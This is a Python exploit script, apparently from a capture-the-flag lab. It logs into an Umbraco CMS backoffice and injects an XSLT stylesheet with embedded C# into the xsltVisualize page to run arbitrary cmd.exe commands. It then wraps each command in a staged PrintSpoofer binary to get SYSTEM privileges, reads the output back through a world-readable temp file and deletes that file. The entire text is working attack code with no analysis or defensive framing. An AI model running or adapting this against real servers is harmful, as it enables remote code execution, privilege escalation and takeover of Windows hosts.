#!/usr/bin/env python3
# Runs a command AS SYSTEM via PrintSpoofer (staged at C:\Windows\Temp\ps.exe),
# redirecting output to a temp file and granting Everyone read access so our
# unprivileged app-pool RCE channel can read the result back.
import sys
import base64
import random
import string
import requests
from bs4 import BeautifulSoup

HOST = "http://10.10.XXX.XXX"
LOGIN = "SG@anthem.com"
PASSWORD = "[REDACTED_PASSWORD]"


def run_cmd_raw(cmd_text):
    cmd_b64 = base64.b64encode(cmd_text.encode('utf-8')).decode()
    payload = f'''<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft-com:xslt" xmlns:csharp_user="http://csharp.mycompany.com/mynamespace"><msxsl:script language="C#" implements-prefix="csharp_user">public string xml() {{ string cmdb64 = "{cmd_b64}"; string cmdtext = System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(cmdb64)); System.Diagnostics.Process proc = new System.Diagnostics.Process(); proc.StartInfo.FileName = "cmd.exe"; proc.StartInfo.Arguments = "/c " + cmdtext; proc.StartInfo.UseShellExecute = false; proc.StartInfo.RedirectStandardOutput = true; proc.StartInfo.RedirectStandardError = true; proc.Start(); string output = proc.StandardOutput.ReadToEnd() + proc.StandardError.ReadToEnd(); return output; }} </msxsl:script><xsl:template match="/"> <xsl:value-of select="csharp_user:xml()"/> </xsl:template> </xsl:stylesheet>'''

    s = requests.session()
    s.get(HOST + "/umbraco/")
    r2 = s.post(HOST + "/umbraco/backoffice/UmbracoApi/Authentication/PostLogin",
                json={"username": LOGIN, "password": PASSWORD})
    if r2.status_code != 200:
        raise RuntimeError(f"login failed: {r2.status_code} {r2.text}")

    r3 = s.get(HOST + "/umbraco/developer/Xslt/xsltVisualize.aspx")
    soup = BeautifulSoup(r3.text, 'html.parser')
    VIEWSTATE = soup.find(id="__VIEWSTATE")['value']
    VIEWSTATEGENERATOR = soup.find(id="__VIEWSTATEGENERATOR")['value']
    UMBXSRFTOKEN = s.cookies['UMB-XSRF-TOKEN']
    headers = {'UMB-XSRF-TOKEN': UMBXSRFTOKEN}

    data = {
        "__EVENTTARGET": "",
        "__EVENTARGUMENT": "",
        "__VIEWSTATE": VIEWSTATE,
        "__VIEWSTATEGENERATOR": VIEWSTATEGENERATOR,
        "ctl00$body$xsltSelection": payload,
        "ctl00$body$contentPicker$ContentIdValue": "",
        "ctl00$body$visualizeDo": "Visualize+XSLT",
    }

    r4 = s.post(HOST + "/umbraco/developer/Xslt/xsltVisualize.aspx", data=data, headers=headers, timeout=30)
    soup2 = BeautifulSoup(r4.text, 'html.parser')
    result_div = soup2.find(id="result")
    return result_div.get_text() if result_div else f"(no #result div; raw len {len(r4.text)})"


def sys_exec(cmd_text):
    tag = ''.join(random.choices(string.ascii_lowercase, k=8))
    outfile = f"C:\\Windows\\Temp\\o_{tag}.txt"
    wrapped = f'C:\\Windows\\Temp\\ps.exe -c "cmd /c {cmd_text} > {outfile} 2>&1 && icacls {outfile} /grant Everyone:F"'
    run_cmd_raw(wrapped)
    out = run_cmd_raw(f"type {outfile}")
    run_cmd_raw(f"del {outfile}")
    return out


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "whoami"
    print(sys_exec(cmd))
